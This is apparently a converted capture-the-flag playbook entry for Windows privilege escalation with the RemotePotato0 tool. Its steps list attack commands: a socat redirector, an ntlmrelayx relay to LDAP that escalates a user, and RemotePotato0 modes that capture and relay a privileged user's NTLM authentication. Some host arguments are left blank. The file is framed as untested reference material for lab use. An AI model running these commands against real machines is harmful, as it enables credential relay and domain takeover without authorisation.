---
id: challenge-windows-privesc-with-remotepotato-fe57d7
name: windows privesc with remotepotato
description: Reference: RemotePotato0 According to the RemotePotato0's README, it abuses the DCOM activation service and trigger an NTLM authentication of any user currently logged on in the target machine. It is required that a privileged user is logged on the same machine (e.g. a Domain Admin user). We can download the executable from https://github.com/antonioCoco/RemotePotato0.
category: pwn
triggers: [windows privesc with remotepotato, general, unknown, windows, privesc, remotepotato]
tools: [socat]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-60e029abda1b
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# windows privesc with remotepotato

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-60e029abda1b.json` (`TECH-F0B59512E09FA5EA`)
**Source validation:** `imported`

## When to use

- windows privesc with remotepotato
- general
- Unknown

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

```bash
# In attack machine
sudo socat tcp-listen:135,fork,reuseaddr tcp::9999 &
sudo ntlmrelayx.py -t ldap:// --no-wcf-server --escalate-user normal_user

# In target machine
# -m 0: Module (Rpc2Http cross protocol relay server + potato trigger)
# -r: Remote HTTP relay server
# -x: Rogue Oxid resolver ip
# -p: Rogue Oxid resolver port
# -s: Session id for the Cross Session Activation Attack
.\RemotePotato0.exe -m 0 -r  -x  -p 9999 -s 1
```

### 2. Documented command 2

Run the documented command 2 and inspect its output.

```bash
# -l: RPC Relay server listening port
.\RemotePotato0.exe -m 1 -l 9997 -r 

rpcping -s 127.0.0.1 -e 9997 -a connect -u ntlm
```

### 3. Documented command 3

Run the documented command 3 and inspect its output.

```bash
query user
.\RemotePotato0.exe -m 2 -x  -p 9999 -s 1
```

### 4. Documented command 4

Run the documented command 4 and inspect its output.

```bash
.\RemotePotato0.exe -m 3 -l 9997

rpcping -s 127.0.0.1 -e 9997 -a connect -u ntlm
```

## Placeholders to review

`RPC`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
